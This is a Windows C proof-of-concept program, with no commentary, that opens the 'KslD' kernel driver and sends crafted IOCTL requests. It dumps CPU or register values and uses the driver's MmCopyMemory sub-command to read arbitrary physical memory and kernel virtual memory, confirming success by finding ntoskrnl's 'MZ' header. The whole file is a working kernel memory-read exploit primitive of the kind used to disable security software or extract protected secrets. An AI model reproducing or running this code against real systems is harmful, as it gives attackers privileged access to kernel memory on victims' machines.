#include <windows.h>
#include <stdio.h>
#include <psapi.h>
#pragma comment(lib, "advapi32.lib")
#define KSLD_IOCTL 0x222044
int main(void) {
    HANDLE dev = CreateFileW(L"\\\\.\\KslD", GENERIC_READ|GENERIC_WRITE,
        FILE_SHARE_READ|FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (dev == INVALID_HANDLE_VALUE) { printf("Cannot open: %lu\n", GetLastError()); return 1; }

    /* Sub-cmd 0x02 with cpu = 0xFFFFFFFF (current CPU) */
    printf("=== Sub-cmd 0x02 (cpu=FFFFFFFF) ===\n");
    {
        struct { unsigned long cmd; unsigned long cpu; } in = {2, 0xFFFFFFFF};
        unsigned char out[0x1C0] = {};
        DWORD ret = 0;
        if (DeviceIoControl(dev, KSLD_IOCTL, &in, 8, out, sizeof(out), &ret, NULL)) {
            printf("ret=%lu\n", (unsigned long)ret);
            for (unsigned long i = 0; i + 16 <= ret; i += 16) {
                char name[9] = {}; memcpy(name, out+i, 8);
                unsigned long long val = *(unsigned long long*)(out+i+8);
                if (name[0] && val) printf("  %-8s = 0x%016llX\n", name, val);
            }
        } else printf("FAIL: %lu\n", GetLastError());
    }

    /* Sub-cmd 0x0C (MmCopyMemory) with proper buffer (>= 4096) */
    printf("\n=== Sub-cmd 0x0C (MmCopyMemory, phys PA=0x1000, 8 bytes) ===\n");
    {
        struct { unsigned long cmd; unsigned long res; unsigned long long addr; unsigned long long sz; unsigned long dir; unsigned long pad; } in = {0x0C, 0, 0x1000, 8, 1, 0};
        unsigned char out[4096] = {};
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(dev, KSLD_IOCTL, &in, 32, out, 4096, &ret, NULL);
        printf("ok=%d ret=%lu err=%lu\n", ok, (unsigned long)ret, ok?0:(unsigned long)GetLastError());
        if (ok && ret >= 8) printf("data: %02X %02X %02X %02X %02X %02X %02X %02X\n",
            out[0],out[1],out[2],out[3],out[4],out[5],out[6],out[7]);
    }

    /* Sub-cmd 0x0C virtual: read ntoskrnl MZ */
    printf("\n=== Sub-cmd 0x0C (kernel virtual) ===\n");
    {
        /* Get ntoskrnl base from PSAPI */
        void* d[1024]; unsigned long n;
        unsigned long long kbase = 0;
        if (EnumDeviceDrivers(d, sizeof(d), &n)) {
            for (unsigned long i = 0; i < n/sizeof(void*); i++) {
                char nm[256]; GetDeviceDriverBaseNameA(d[i], nm, 256);
                if (!_stricmp(nm, "ntoskrnl.exe")) { kbase = (unsigned long long)d[i]; break; }
            }
        }
        printf("ntoskrnl = 0x%llX\n", kbase);
        if (kbase) {
            struct { unsigned long cmd; unsigned long res; unsigned long long addr; unsigned long long sz; unsigned long dir; unsigned long pad; } in = {0x0C, 0, kbase, 2, 2, 0};
            unsigned char out[4096] = {};
            DWORD ret = 0;
            BOOL ok = DeviceIoControl(dev, KSLD_IOCTL, &in, 32, out, 4096, &ret, NULL);
            printf("ok=%d ret=%lu err=%lu\n", ok, (unsigned long)ret, ok?0:(unsigned long)GetLastError());
            if (ok && ret >= 2) printf("MZ = 0x%02X%02X (%s)\n", out[0], out[1],
                (out[0]==0x4D && out[1]==0x5A) ? "MZ OK!" : "BAD");
        }
    }

    CloseHandle(dev);
    return 0;
}
